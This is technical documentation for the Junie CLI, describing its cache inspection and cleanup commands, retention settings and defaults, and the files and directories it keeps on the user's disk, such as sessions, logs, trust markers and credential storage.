- **Versions**: installed Junie CLI builds and their unpacked bundled skills and agents.
- **Updates**: downloaded update archives.
- **Logs**: Junie CLI process logs and LLM streaming logs.

The output ends with the active cache policy: the effective value of each [cache setting](#configure-cleanup) and
where it comes from (`default`, `nightly channel default`, or `settings.json`).

## Clean up the cache

1. Preview what will be removed:

   ```bash
   junie cache clean --dry-run
   ```

   The output lists cleanup candidates and the estimated amount of disk space you can reclaim.

2. Remove the candidates:

   ```bash
   junie cache clean
   ```

   The output lists the removed items, any errors, and the total amount of reclaimed disk space.

| Option         | Description                                                                               |
|----------------|-------------------------------------------------------------------------------------------|
| `--dry-run`    | Show what would be removed without deleting anything.                                     |
| `--sessions`   | Also remove old finished saved sessions. See [Delete old sessions](#delete-old-sessions). |
| `--help`, `-h` | Show help for the command. `junie cache --help` also lists the available subcommands.     |
{width="706"}

Sizes are shown in binary units: `KiB`, `MiB`, `GiB` (1 KiB = 1,024 bytes). The reclaimed size can differ slightly
from the change in free disk space reported by your operating system.

## What gets removed

Junie CLI removes only data that it recognizes and that is safe to delete:

- **Old versions**: Junie CLI keeps the three latest versions by default, plus the current and running versions,
  versions used by any running Junie CLI process, versions required by a pending update, and recently used versions.
  A version counts as recently used if Junie CLI was started from it within the last 14 days, or within the last 5
  days on the nightly channel (configurable with [`cacheRecentVersionDays`](#configure-cleanup)).
- **Update archives**: archives older than 7 days by default that are not needed by a pending update.
- **Logs**: logs older than 30 days by default that do not belong to a running Junie CLI process.

You can change these limits in the [settings file](#configure-cleanup).

Junie CLI never removes your settings, credentials, projects, custom models, your own skills and agents, project
skills, or unknown files.

## Delete old sessions

To also remove saved sessions, add the `--sessions` option. Preview the result first:

```bash
junie cache clean --dry-run --sessions
```

Then delete the sessions:

```bash
junie cache clean --sessions
```

Junie CLI deletes only sessions that finished (completed, failed, or were canceled) and haven't been updated for more
than 90 days (configurable with [`cacheSessionDays`](#configure-cleanup)). Running, unfinished, and recent sessions are
always kept. Sessions that are open in any running Junie CLI process, for example resumed in another terminal or in
your IDE, are also kept, however old they are. Deleting a session removes its history, events, and terminal output.
This data cannot be recovered, and the session cannot be resumed.

To delete such sessions automatically, enable [`cacheAutoPruneSessions`](#configure-cleanup).

## Automatic pruning

In interactive and ACP sessions, Junie CLI periodically removes old versions, update archives, and logs in the
background, at most once every 24 hours. Automatic pruning follows the same rules as `junie cache clean`. It deletes
saved sessions only if you enable [`cacheAutoPruneSessions`](#configure-cleanup), using the same rules as
`junie cache clean --sessions`.

Automatic pruning works only for Junie CLI installed with the [install script](Junie-CLI.md) and with auto-updates
enabled. It does not run in [headless mode](Junie-headless.md).

## Configure cleanup

Cache settings are stored in the global settings file `~/.junie/settings.json` (or `$JUNIE_HOME/settings.json` if
the [`JUNIE_HOME`](Environment-variables.md) environment variable is set). They are not read from the project
[`config.json`](Junie-CLI-configuration.md) file.

| Setting                  | Default                     | Description                                                                                                  |
|--------------------------|-----------------------------|--------------------------------------------------------------------------------------------------------------|
| `cacheAutoPrune`         | `true`                      | Enables automatic pruning. Manual `junie cache clean` works regardless of this value.                        |
| `cacheAutoPruneSessions` | `false`                     | Also deletes old finished sessions during automatic pruning. Has no effect if `cacheAutoPrune` is `false`.   |
| `cacheKeepVersions`      | `3`                         | Number of the latest versions to keep. Must be greater than `0`.                                             |
| `cacheRecentVersionDays` | `14` (`5` on nightly)       | Versions started within this number of days are kept. `0` keeps only the latest and protected versions.     |
| `cacheLogDays`           | `30`                        | Logs older than this number of days can be removed.                                                          |
| `cacheUpdateDays`        | `7`                         | Update archives older than this number of days can be removed.                                               |
| `cacheSessionDays`       | `90`                        | Finished sessions not updated for this number of days can be removed with `--sessions` or automatically.     |
{width="706"}

Add the settings you want to change to your existing settings file, for example:

```json
{
  "cacheAutoPrune": true,
  "cacheAutoPruneSessions": false,
  "cacheKeepVersions": 3,
  "cacheRecentVersionDays": 14,
  "cacheLogDays": 30,
  "cacheUpdateDays": 7,
  "cacheSessionDays": 90
}
```

Values can be JSON booleans and numbers or the same values as strings, for example `30` or `"30"`. Day limits must be
integers greater than or equal to `0`. If a value is invalid, Junie CLI ignores it and uses the default for that setting
instead. `junie cache` and `junie cache clean` print a warning, and automatic pruning logs it. Other settings and
cleanup are not affected. Unknown keys are ignored.

## Troubleshooting

- **Cleanup is skipped because another cleanup is running**: only one cache cleanup can run at a time. Wait and run
  the command again.
- **Some items were not removed**: run `junie cache` to see the remaining items and the reasons they are kept.
- **Cleanup reports errors**: a failed deletion can leave partially removed directories. Check the error messages and
  run `junie cache clean` again.
- **Built-in skills and agents disappeared in a long-running session**: cleanup started by another Junie CLI process
  may have removed the bundled assets of an old version. Restart Junie CLI.

#### Junie CLI: What is stored on the user's disk

# Junie CLI: What is stored on the user's disk

This document describes what data the `junie` CLI stores on the user's disk, where it is stored, and what it is used for.

For cleanup commands, settings, defaults, and protection rules, see the [cache management guide](junie-cli-cache.md).

## Base `junieHome` directory

The main user directory for the CLI is `junieHome`.

The path is resolved in this order:

1. the `JUNIE_HOME` environment variable
2. the `junie.home` system property
3. the default directory `~/.junie`

Examples:

- macOS / Linux: `~/.junie`
- Windows: `%USERPROFILE%/.junie`

## What is stored inside `junieHome`

### `logs/`

Directory for CLI logs. It is created when the application starts.

`junie cache` reports log usage here. Eligible old logs can be removed by manual cleanup or automatic pruning; see [log cleanup](junie-cli-cache.md#logs) for retention and protection rules.

Typical files:

- `log-<yyyy-MM-dd_HHmmss>-pid-<pid>.log` — process log for one CLI run
- `junie-acp-<yyyy-MM-dd_HHmmss>-pid-<pid>.log` — ACP JSON-RPC wire traffic (IN/OUT). In ACP mode, created when `--acp-logging=true` is passed or `JUNIE_ACP_LOGGING=true` is set; an explicit `--acp-logging=false` overrides the environment variable. Development builds also provide `/acp-logging start|stop`

Before authentication, Junie CLI reports its version, PID, and absolute application log path to `stderr`, along with any
logging initialization errors. Collect logs from the reported location: each process can use a different `JUNIE_HOME`.

Additional secure-storage diagnostics mark the start and completion of the native availability check and credential reads,
and report fallback selection. These records omit keys, values, and subprocess output; existing error messages retain
their diagnostic details. A start without a completion record shows where execution was interrupted.

At startup, the process log records command-line parameters only when `--dump-cmd-parameters=true` is passed or
`JUNIE_DUMP_CMD_PARAMETERS` is truthy (`true`, `1`, `yes`, `on`), and environment variables only when
`--dump-env-vars=true` is passed or `JUNIE_DUMP_ENV_VARS` is truthy. An explicit `--dump-cmd-parameters=false` or
`--dump-env-vars=false` overrides the matching environment variable. Values are recorded as provided, so the process log
can contain credentials and other sensitive data passed to Junie.

### `settings.json`

File with CLI user settings.

At the moment, it stores values such as:

- `braveMode`
- `modelForLaunch`
- `selectedTheme`
- `sessionCount`
- `junieId`
- `shareAnonymousStatistics`

Format: JSON.

Global cache settings are also stored here. See [cache settings and defaults](junie-cli-cache.md#global-settings-and-defaults) for their names, types, validation rules, and a JSON example.

### `versions/<version>/`

Version-specific unpacked bundled skills and agents. These directories are cache assets, distinct from user-managed skills and agents.

Bundled assets and installed builds share version retention. Each version directory can contain a `.last-used` marker recording recent use. See [version retention and protection rules](junie-cli-cache.md#versions) for cleanup eligibility across both locations.

### `sessions/`

Directory with saved CLI sessions.

> **Warning: `junie cache clean --sessions` without `--dry-run` permanently deletes eligible saved session history, events, and task-bound data without confirmation. Deleted sessions cannot be resumed.** Ordinary cleanup without `--sessions` never deletes sessions, and automatic pruning deletes them only when `cacheAutoPruneSessions` is `true`. `junie cache clean --dry-run --sessions` deletes nothing.

Saved sessions are user data, not ordinary cache. See [saved session cleanup](junie-cli-cache.md#saved-sessions) for opt-in deletion eligibility and recovery limitations.

Structure:

- `sessions/index.jsonl` — session index for CLI resume/listing, one JSON record per line (`sessionId`, `createdAt`, `updatedAt`, optional `lastPromptAt`, `taskName`, `projectDir`)
- `sessions/<sessionId>/summary.json` — session details for cost display, cleanup lifecycle checks, and import; includes identity, timestamps, title, project path, lifecycle, and main-agent/subagent model usage
- `sessions/<sessionId>/session_metadata.json` — authoritative user choices (`archived`, optional `explicitTitle`) and the optional immediate parent session ID (`forkedFrom`); older Junie versions do not rewrite this file
- `sessions/<sessionId>/session_metadata.json.lock` — persistent OS lock for metadata changes to that session
- `sessions/index.jsonl.lock` — persistent OS lock for index read-modify-write operations
- `sessions/agent-workbench-archive-state.jsonl` — legacy AIR archive journal, shared by all projects in this Junie home
- `sessions/air-archive-import-v1.done` — marker for the one-time import of that journal into per-session metadata; keep it when cleaning caches
- `sessions/<sessionId>/conversation-summary.md` — compacted conversation summary text written after chat history compression; used by Junie Live session sync. Generated summaries contain one `# Channel: <channel identity>` block per Slack channel, including single-channel sessions, with channel-local topics and voice meeting context folded into the Slack channel where the meeting started. Legacy unlabelled summaries gain channel headings on the next generated summary, not when compression has no new messages.
- `sessions/<sessionId>/events.jsonl` — session event stream
- `sessions/<sessionId>/settings.json` — session model, permissions, and selected ACP custom instructions; Junie restores these settings on resume and copies them on fork
- `sessions/<sessionId>/state.json` — latest saved agent state
- `sessions/<sessionId>/checkpoints/<sha256(responseId)>.json` — fork checkpoint published after a completed agent
  response: the response id, the `sha256:` fingerprint of the response text as sent over ACP, the `events.jsonl` byte
  length at that moment and the exact agent state that followed the response (as it is written to `state.json`); the
  file is named by a digest because the id arrives from the ACP client; the task folders a fork needs are derived from
  the `events.jsonl` prefix
- `sessions/<sessionId>/<taskId>/` — task-bound cache data
- `sessions/<sessionId>/<taskId>/terminal-output/` — retained full stdout/stderr files for large terminal command output

Notes:

- some environment variables inside `state.json` and state events are encrypted through `EnvEncryptionService`
- CLI listing and catalog lookup use `index.jsonl` with per-session metadata overlaid. Resume can recover from persisted state/events even without an index row. `summary.json` supplies cost details; `session_metadata.json` supplies the explicit title, archive state, and fork parent.
- Cache cleanup uses the index's `updatedAt` and reads `summary.json` to check lifecycle. Background summary persistence ignores changes only to the main agent's transient progress `status`; other changes save the latest status alongside the remaining fields. Lifecycle, model usage, and subagent status changes still trigger snapshot persistence.
- Each background summary writer remembers its last confirmed index entry and the index file's identity, size, and timestamps. Detail-only updates save `summary.json` but skip index locking, reading, and decoding when those attributes still match. A changed or missing index, an unconfirmed update, or a fresh writer takes the normal locked path. Filesystems without a file identity use the normal path. An unchanged index entry is not rewritten, and its mutable copy is created only when the entry needs changing.
- Live prompts update `lastPromptAt` in the snapshot and index without changing `updatedAt`. AIR lists sort by `lastPromptAt` when present, falling back to `updatedAt` for older sessions or when an older Junie writer drops this derived field; forked sessions inherit the parent's `lastPromptAt`.
- AIR session-index listing sorts index entries before reading per-session metadata and checking persisted state/history. It validates candidates until it fills the requested page and finds one more matching entry for pagination. Missing or unreadable candidates are skipped; archive, project and title metadata are applied before returning a row. The complete index is still read and sorted for each request.
- Naming a live session explicitly makes it eligible for listing even before its first prompt. The normal background summary write adds its index row; the title command does not wait for that write. Unnamed sessions without a prompt are not indexed. The title event is written through the normal event pipeline; naming does not synthesize a mode-change event.
- `archived` (default `false`), `explicitTitle` (default absent), and `forkedFrom` (default absent) live only in `session_metadata.json`. A fork records its immediate parent there. Archiving keeps history; an explicit title takes precedence over automatic naming, stale index rows, snapshots, and journal titles. AIR ACP metadata methods do not advance activity timestamps; CLI and ACP `/title` still update `updatedAt`. A metadata change is acknowledged after its file is atomically replaced.
- Older Junie versions ignore `session_metadata.json`, but their index and snapshot rewrites cannot erase its contents. An older `/title` may therefore display a different title until the session is opened in the new version. New versions serialize metadata changes to the same session across processes and preserve fields that a change does not touch; concurrent changes to the same field use last-writer-wins semantics.
- Before first enabling ACP v1 `sessionIndex`, Junie imports matching archive states from the legacy AIR journal across this Junie home into `session_metadata.json`. The import is serialized with the shared index lock and records completion in `air-archive-import-v1.done`; later startups do not reread the journal. A failed import does not block ACP initialization and is retried on the next connection. Import never replaces an archive state already set in per-session metadata, including after a partial import. The original journal remains for older AIR versions. Deleting the completion marker can reapply old archive state only where per-session archive state has never been set.
- background snapshot and index writes remain best-effort. The shared index lock remains after release so processes continue locking the same inode; older `summary.json.lock` files may remain on disk but are no longer used.
- the index and events are used to restore the history and state of interactive sessions
- `/branch` in the CLI and `session/fork` over ACP duplicate the whole `sessions/<sessionId>/` directory under a new
  session id and add an index record for it, so a branch is an ordinary, self-contained session directory and the
  original is left untouched; a `session/fork` at a specific response copies only what its checkpoint names: the
  `events.jsonl` prefix up to the checkpoint offset, the checkpoint state as `state.json`, the referenced task folders,
  and the earlier checkpoints — staged and moved into place in one step. A response without a checkpoint cannot be
  forked exactly and is rejected
- terminal command output is buffered in memory and only written to a `terminal-output/` file once it grows past the
  session event output cap (64 KB); smaller output is kept inline in the event stream and never creates a file. This means
  small/internal commands (for example the `/pull-request` discovery calls) leave no files behind
- internal shell-state markers and the shell-state dump after them (which can include environment variables) are kept
  only in a bounded in-memory buffer and are never written to disk, regardless of the output size; each command writes at
  most one `terminal-output/` file, which holds visible output up to its hard size limit
- terminal output files are task-bound and referenced from terminal transcript events only when output is larger than the
  session event output cap
- unreferenced generated terminal output files are cleaned up from the task folder when that task reaches a terminal state
- truncated terminal command results start with the corresponding retained `terminal-output/` file path so the agent can
  inspect retained stdout/stderr when important details are outside the displayed output; each file has a hard 256 MiB
  size limit, including an explicit truncation marker, while the in-memory bounded view keeps its beginning and end
  with an explicit middle-truncation marker between them
- internal commands whose output is parsed as data (for example PR diffs, review-thread JSON, and `git show` file
  content) read the complete output from the retained `terminal-output/` file up to 32M chars; above that limit or when
  the capture reaches its disk limit, the read fails with an explicit error instead of loading the file or using the
  truncated view
- if output cannot spill to disk, complete-data reads fail with an explicit error when the in-memory output is truncated
- the terminal status of a background command shows only the newest output since the last check, read from a bounded
  in-memory window by absolute char offset; a poll can return up to 64K chars before truncation, but only up to the newest
  32K chars after output exceeds the 64K capture limit; older new output can be omitted from that view, and its `Full log`
  line points to the retained `terminal-output/` file, which holds visible output up to its hard size limit, while it exists

### `/cost-statistics` cache

`/cost-statistics` stores a reduced per-session cost aggregate in the existing `stats-aggregate.json` file next to each
session. The file is shared with `/stats`: separate `stats` and `cost` sections use the common fingerprint
(`updatedAt` from the session index, `events.jsonl` size and modification time) and format version 4. A changed
fingerprint triggers a line-by-line transcript scan that decodes only cost snapshot records; unchanged aggregates are
loaded from disk, so no startup prewarm is needed and raw cost snapshots are not retained in memory.
All-time totals cover every saved session, including the ones that contain media. Media snapshots carry valid totals but
no cost attribution, so such sessions are left out of the attribution rows only, and the report states how many sessions
were excluded from them. Advanced attribution is available separately through `/cost-attribution` to JetBrains employees;
it is not cached at all and scans the transcripts on every invocation, reading each session once. Its all-time report
drops media sessions entirely, because every row it renders is an attribution, and states how many sessions it left out.

Format:

- `index.jsonl` and `events.jsonl` — JSONL
- `state.json`, `settings.json`, and `summary.json` — JSON
- `conversation-summary.md` — markdown text
- `<taskId>/terminal-output/` — text files

### `teleport/`

Default destination of `/teleport`: `teleport/teleport-<sessionId>.zip`, a copy of `sessions/<sessionId>/` with environment variable values removed plus a manifest and, when the working copy had uncommitted changes, a git bundle of them. These archives are meant to be moved to another machine and opened there with `/continue <zip>`; they contain the full conversation and terminal output and are never deleted automatically. See [moving a session to another machine](junie-cli.md#moving-a-session-to-another-machine).

A session restored by `/continue` over an existing one keeps the previous copy as `sessions/<sessionId>.replaced-<timestamp>/`.

### `acp-prompt-attachments/`

Temporary files materialized from inline ACP images and blob resources.

Structure:

- `acp-prompt-attachments/.root.lock` — coordinates cleanup and run creation between ACP processes
- `acp-prompt-attachments/<runId>/.lock` — exclusive lock held while that ACP process is running
- `acp-prompt-attachments/<runId>/<sessionId>/` — materialized files owned by one ACP session

Closing an ACP session deletes its session directory immediately. Graceful ACP process shutdown also deletes the process's
UUID-named run directory. A hard process termination releases the run lock through the operating system; the next ACP
startup deletes that unlocked run directory, as well as legacy session directories created directly under
`acp-prompt-attachments/`. Startup never deletes a run directory locked by another live ACP process, and cleanup does not
follow symbolic links.

Cleanup and storage-preparation failures are logged instead of preventing ACP startup. Text-only prompts remain available
when attachment storage cannot be prepared, while inline image and blob materialization is rejected. Junie does not impose
ACP-specific attachment size, count, or aggregate limits when materializing these files.

### `processes/`

Session latches that tell Junie processes which sessions are open on this machine.

Structure:

- `processes/<pid>-<sessionId>-<nonce>.json` — one latch per live session of a process; unsafe characters in the session
  id are replaced with `_`. The JSON content (`pid`, `sessionId`, `projectPath`, `startedAt`, `version`) is not
  needed to judge liveness
- `processes/inbox-<pid>/` - owner-only (`0700` on POSIX, owner-only ACL on Windows) message inbox created by
  interactive and ACP processes on Nightly, EAP, and Experimental. `junie send <session> "<message>"` writes
  `<senderPid>-<id>.request.json` (`sessionId`, `message`) atomically, the receiving process checks the inbox every
  250 ms, deletes the request, and writes `<senderPid>-<id>.reply.json`, which the sender reads and deletes. Replies
  whose sender is no longer running are deleted. The inbox is deleted when the process shuts down, or by the next
  process that creates an inbox if its PID is not running. Sandboxed commands are always denied read and write access
  to `processes/`

Every Junie process publishes latches, including interactive, gateway, ACP and headless runs. A latch is written
atomically through a `*.json.tmp` file when a session becomes live in the process and deleted when the session closes or
the process shuts down gracefully.

Liveness is decided by the file name alone: a session is open while the PID in the name of one of its latches is running.
Locked or corrupt latches still count as live if their PID is running. When routing a message, `junie send` checks the
exact session ID if the latch contents can be read. A latch or `*.json.tmp` file is deleted only when its PID is not
running, either by a reader or by the next process with the same PID when it starts publishing.

[Cache cleanup](junie-cli-cache.md#saved-sessions) never deletes a saved session that has a live latch, and it also
keeps the versions recorded in live latches. The `version` field is read best-effort for that purpose; a latch whose
content cannot be read still protects its session.

### `misc/`

Directory for small internal CLI files.

Here, `junie` stores small internal files as separate key-based entries.

#### `misc/config_hashes.json`

Hashes of local custom skill configurations.

Used to track new, updated, and problematic local skill file configurations.

#### `misc/migration_state.json`

Migration state for user and project settings imported from other products.

Contains the list of already processed projects.

#### `misc/junie_mixes_<hash>.json`

Last accepted Junie Mixes catalog for one feature-flag source. The hash is derived from the channel and the base URL the catalog was fetched from, and the file also stores both, so one source never supplies another source's presets.

Junie revalidates the catalog against the running version on every read and uses it only when the remote feature flags cannot be loaded at startup. A remote catalog that is removed deletes this file; a malformed one leaves it unchanged.

### `secure_credentials.json`

Fallback secret storage file.

It is used only when system secure storage is unavailable:

- macOS Keychain
- Windows Credential Manager
- Linux Secret Service

If fallback storage is enabled, secrets are stored in this file as JSON.

This is sensitive data.

Project trust keys are never stored in this fallback file. Junie stores one random authentication key in native macOS Keychain, Windows Credential Manager, or Linux Secret Service, and falls back to an owner-only `trust/authentication-key` file when native secure storage is unavailable, locked, failing, or holds invalid key material. A trust selection is kept in memory for the current process only if even that file cannot be written.

### `trust/`

Directory containing one JSON marker per trusted exact-project or parent-directory scope. Marker filenames are SHA-256 hashes derived from the marker kind and canonical path. Marker contents include the version, marker kind, and canonical path plus an HMAC-SHA256 integrity code authenticated by the project trust key. The directory may also hold `authentication-key`, the owner-only fallback copy of that key used when native secure storage cannot hold it.

Junie ignores malformed, renamed, symlinked, oversized, or incorrectly authenticated markers. Marker writes are atomic and use owner-only permissions on POSIX systems. Deleting an exact marker revokes that project; deleting a parent marker revokes inherited trust for its descendant projects on the next process launch. Choosing **Keep untrusted** does not write a marker. Separate markers also prevent one stale scope or concurrent Junie process from replacing unrelated trust decisions.

Interactive UI, non-interactive JSON, ACP, Gateway, and child subagent repository launches all consult these markers (plus verified linked git worktrees of an already trusted project, which inherit that trust automatically without writing their own marker). Interactive UI launches show the trust prompt when no valid exact-project or ancestor marker exists; non-interactive JSON, ACP, Gateway, and child-root launches fail closed with an isolated temporary `.junie` directory unless a valid trust marker exists or `--trust-project` (`JUNIE_TRUST_PROJECT=true`) is passed to trust the workspace in memory for the current process without writing markers to `trust/`. When a headless CLI run resolves as untrusted and `<project>/.junie` contains configuration files, Junie writes a diagnostic notice to `stderr`. The user home directory is never trusted: options that would trust it (directly, through `--trust-project`, or through a recursive parent scope containing it) are not offered and are refused by the resolver.

`trust/mcp/` holds additive per-server MCP startup approval markers authenticated with the same project trust HMAC key. Each marker file `<sha256>.json` binds `(anchorPath, serverName, payloadFingerprint)` with a domain-separated HMAC-SHA256 tag, where `anchorPath` resolves via verified `.git` worktree back-links to the main working tree root so linked git worktrees share approved server payloads across parallel branches while blocking unapproved or newly modified server definitions in `APPROVAL_REQUIRED` until approved. `payloadFingerprint` hashes normalized transport fields (`command`, `args`, sorted `env`, or `url`, sorted `headers`, `oauth`) and excludes `sourcePath`, `enabled`, and `timeout`. Removing a project MCP server through `/mcp` revokes its markers for that repository anchor.

### `sandbox.json` and `sandbox-runtime/`

`sandbox.json` is the user-editable sandbox policy. `sandbox-runtime/` holds generated session settings passed to `srt`; sandboxed commands are explicitly denied writes to both locations, and generated files are removed when the owning project scope closes.

### `mcp/mcp.json`

User MCP server configuration for Junie only (not read by other coding agents).

JetBrains Air stores its shared user MCP configuration separately in `~/.jetbrains/mcp/mcp.json` (**Settings | AI | Air | MCP Servers**).
Air passes enabled servers to new sessions. Junie-local servers take precedence over same-named session servers.

### `models/`

Custom user model profiles.

The CLI scans this directory for `*.json` files and loads model profiles from them.

### `agent-skills/`

User agent skills.

The CLI reads skills from:

- `<project>/.junie/agent-skills`
- `<junieHome>/agent-skills`

User files inside `junieHome` are stored in this directory.

## What may be stored outside `junieHome`

### Managed installation (`JUNIE_DATA`)

The managed installer stores builds under `JUNIE_DATA/versions/<version>/` and completed downloads under `JUNIE_DATA/updates/` (default `~/.local/share/junie` on macOS/Linux). `current` identifies the selected version.

Installed builds share [version retention](junie-cli-cache.md#versions) with bundled assets under `JUNIE_HOME/versions`. Completed downloads have separate [update archive cleanup rules](junie-cli-cache.md#update-archives).

Cleanup coordination files remain under `JUNIE_HOME`: `cache.lock` coordinates cache deletion, and `cache-last-prune` records automatic pruning attempts. See [automatic pruning](junie-cli-cache.md#automatic-pruning) for scheduling and [safety and troubleshooting](junie-cli-cache.md#safety-and-troubleshooting) for cleanup limitations.

### `<project>/.junie/mcp/mcp.json`

Project-level MCP configuration for Junie only (not read by other ACP agents).

This configuration overrides same-named user-level or ACP session servers.

### `<project>/.junie/models`

Project-level custom model profiles.

These take priority over user profiles from `<junieHome>/models`.

## Short summary

If you only look at the CLI's global user data, the main locations are:

- `~/.junie/settings.json`
- `~/.junie/sessions/`
- `~/.junie/acp-prompt-attachments/` — temporary inline ACP images and blob resources
- `~/.junie/logs/`
- `~/.junie/versions/<version>/`: unpacked bundled skills and agents.
- `~/.junie/trust/`
- `~/.junie/sandbox.json`
- `~/.junie/sandbox-runtime/` — generated sandbox settings
- `~/.junie/misc/`
- `~/.junie/mcp/mcp.json` — Junie-only user MCP configuration
- `~/.junie/models/`
- `~/.junie/agent-skills/`
- `~/.junie/secure_credentials.json` — only if system secure storage is unavailable

The most sensitive locations are:

- `secure_credentials.json`, if fallback storage is used
- the contents of `sessions/`, because they may contain work history and agent state
- the temporary contents of `acp-prompt-attachments/`, because they contain client-supplied prompt attachments
- user model profiles in `models/`, if they contain keys or custom headers

#### Junie CLI cache management

# Junie CLI cache management

Junie CLI can inspect disk usage and remove eligible old versions, update archives, and logs. Saved sessions are user data and are excluded unless you explicitly request their deletion with `--sessions` or enable `cacheAutoPruneSessions`.

> **Warning: `junie cache clean --sessions` without `--dry-run` permanently deletes eligible saved session history, events, and task-bound data without asking for confirmation. Deleted sessions cannot be resumed.** Ordinary `junie cache clean` without `--sessions` never deletes saved sessions, and automatic pruning deletes them only when `cacheAutoPruneSessions` is `true`. Preview with `--dry-run` first; a dry run deletes nothing.

For a description of all user data, see [disk storage](junie-cli-user-disk-storage.md). For other Junie CLI topics, see the [knowledge base](junie-cli.md).

## Commands and options

```sh
junie cache
junie cache clean [--dry-run] [--sessions]
```

`junie cache` without arguments is read-only. It shows all inspected entries, including protected items and the reasons they are kept, and ends with an `Active cache policy:` section that lists the effective value of every cache setting and its source (`default`, `nightly channel default`, or `settings.json`). It reports usage by category and total candidate bytes:

- **Versions**: installed builds and unpacked bundled skills and agents, with shared retention rules.
- **Updates**: completed update archives.
- **Logs**: recognized process and LLM streaming logs.

| Option | Default | Effect |
| --- | --- | --- |
| `--dry-run` | `false` | Previews cleanup candidates and estimated savings without deleting anything. |
| `--sessions` | `false` | Also considers eligible finished saved sessions for deletion. |
| `--help`, `-h` | Not applicable | Shows help for the command. `junie cache --help` also lists the `clean` subcommand. |

`--dry-run` and `--sessions` are boolean options for `clean`. The correct option is `--sessions`; there is no `--session` option.

Examples:

```sh
junie cache --help
junie cache clean -h
junie cache clean --dry-run
junie cache clean
junie cache clean --dry-run --sessions
```

The last command previews both ordinary cache cleanup and eligible session deletion. It does not delete anything.

### Understanding cleanup output

Unlike the full inventory from `junie cache`, cleanup output focuses on actionable entries:

- **Dry run**: the detailed list shows only cleanup candidates, not protected entries.
- **Actual cleanup**: the detailed list shows deleted entries and failed deletions, with bytes actually deleted.
- **Totals and errors**: overall usage totals for `Versions`, `Updates`, and `Logs` remain visible, followed by `Cache estimated reclaimable` (dry run) or `Cache reclaimed` (actual cleanup) for these categories only, together with error messages.
- **Sessions**: with `--sessions`, the session list likewise focuses on candidates in a dry run and deleted sessions or errors in an actual cleanup. Recent and unfinished sessions are not listed as routine retained entries.
- **Final summary**: after the detailed list, cleanup reports counts for `Versions`, `Updates`, `Logs`, and, with `--sessions`, `Sessions`, plus a combined item count and reclaimed bytes. Dry runs report candidate counts and estimated reclaimable bytes instead. The summary's `Reclaimed` and `Estimated reclaimable` values combine cache and session bytes. Protected, failed, and skipped entries are not counted as removed. If cache deletions fail, an actual cleanup adds a `Failed` count after `Total`; the line is omitted when nothing failed. A cleanup with nothing to remove reports zero counts and bytes.

`Versions` counts directories, including installed builds and bundled assets separately even when they share a version name. `Updates` counts archives, `Logs` counts log files (including rotated files), and `Sessions` counts saved sessions. Byte totals measure file contents, not filesystem allocation; they can differ from the change in free disk space reported by your operating system.

Sizes use binary units (`KiB`, `MiB`, `GiB`, and larger), with one decimal place; one `KiB` is 1,024 bytes. For example, 138,198,504 bytes appears as `Reclaimed: 131.8 MiB`. Sizes below 1,024 bytes remain exact byte counts.

When `--sessions` is used, the output ends with a warning that actual cleanup **permanently deletes saved session history**. In a dry run, the warning also makes clear that nothing is deleted. This is an informational warning, not a confirmation prompt.

## Global settings and defaults

Cache settings are read only from `JUNIE_HOME/settings.json`, which defaults to `~/.junie/settings.json`. They are not read from or merged with project `config.json`.

| Setting | Type | Default | Effect |
| --- | --- | --- | --- |
| `cacheAutoPrune` | Boolean | `true` | Enables background pruning. Setting it to `false` does not disable manual cleanup. |
| `cacheAutoPruneSessions` | Boolean | `false` | Also deletes eligible finished saved sessions during background pruning. Has no effect when `cacheAutoPrune` is `false`. |
| `cacheKeepVersions` | Positive integer | `3` | Keeps the latest distinct version names across both version directories, in addition to protected versions. |
| `cacheRecentVersionDays` | Nonnegative integer | `14`, or `5` on the `nightly` update channel | Keeps versions whose `.last-used` marker is newer than this many days. `0` disables the recently used rule; current, running, live, and pending versions stay protected. |
| `cacheLogDays` | Nonnegative integer | `30` | Minimum age in days for eligible logs. |
| `cacheUpdateDays` | Nonnegative integer | `7` | Minimum age in days for eligible completed update archives. |
| `cacheSessionDays` | Nonnegative integer | `90` | Minimum age since a saved session's last update; applies only with `--sessions` or `cacheAutoPruneSessions`. |

The following JSON shows all defaults. Add these properties to your existing settings file without replacing unrelated settings. Values can be JSON booleans and numbers or the same values as strings (for example, `30` or `"30"`), because Junie CLI writes `settings.json` back with string values.

```json
{
  "cacheAutoPrune": true,
  "cacheAutoPruneSessions": false,
  "cacheKeepVersions": 3,
  "cacheRecentVersionDays": 14,
  "cacheLogDays": 30,
  "cacheUpdateDays": 7,
  "cacheSessionDays": 90
}
```

`cacheKeepVersions` must be greater than zero, booleans must be `true` or `false`, and day limits must be integers greater than or equal to zero. An invalid value (including `null`) never prevents cleanup: only that setting falls back to its default (for `cacheRecentVersionDays`, the channel default). `junie cache` and `junie cache clean` print a `Warning: Ignoring invalid ...` line to stderr, and automatic pruning logs the warning. Unknown keys, including misspelled cache keys and structured values, are ignored. The `Active cache policy:` section of `junie cache` shows which values are in effect.

Day cutoffs are strictly older-than: an item at exactly the cutoff is not eligible. A day limit of `0` makes any timestamp before now old enough, but only for recognized, otherwise eligible files or finished sessions. It does not bypass protection rules, make unknown timestamps valid, or disable cleanup.

## Paths and cleanup scope

- **Junie home**: `JUNIE_HOME`, default `~/.junie`, contains logs, saved sessions, settings, and unpacked bundled assets.
- **Managed data**: `JUNIE_DATA`, default `~/.local/share/junie` on macOS and Linux, contains installed builds and update archives.

Cache cleanup does not remove user settings, credentials, projects, custom models, or ACP prompt attachments. It also leaves user-managed `JUNIE_HOME/skills`, `JUNIE_HOME/agents`, and project skills untouched. Unpacked bundled assets under `JUNIE_HOME/versions` are different: old, unprotected version directories can be removed.

### Versions

The `Versions` category combines two locations:

- **Installed builds**: `JUNIE_DATA/versions/<version>/`.
- **Bundled assets**: `JUNIE_HOME/versions/<version>/`, containing unpacked bundled skills and agents.

Retention is based on the union of version names in both locations. By default, Junie CLI keeps the latest three **distinct version names**, not three directories per location. If a version name is protected, its matching directories in both locations are kept.

Version names are compared segment by segment, split at dots. Numeric segments compare as numbers. A non-numeric segment, such as `SNAPSHOT` or `5-eap`, compares as text and ranks above every numeric segment at the same position. A directory named `SNAPSHOT` therefore counts as the newest version, and `1.5-eap` ranks above `1.6`; such a directory occupies a `cacheKeepVersions` slot for as long as it exists.

In addition to the latest versions selected by `cacheKeepVersions`, cleanup protects:

- **Current version**: the version selected by the managed installation's verified `current` pointer.
- **Running version**: the running process's `productVersion`, including its bundled assets.
- **Live executable versions**: versions from which a live Junie process is running.
- **Live session versions**: versions recorded in the session latches under `JUNIE_HOME/processes` whose process is still running. Every Junie process with an open session writes such a latch, so this covers processes whose executable path cannot be read.
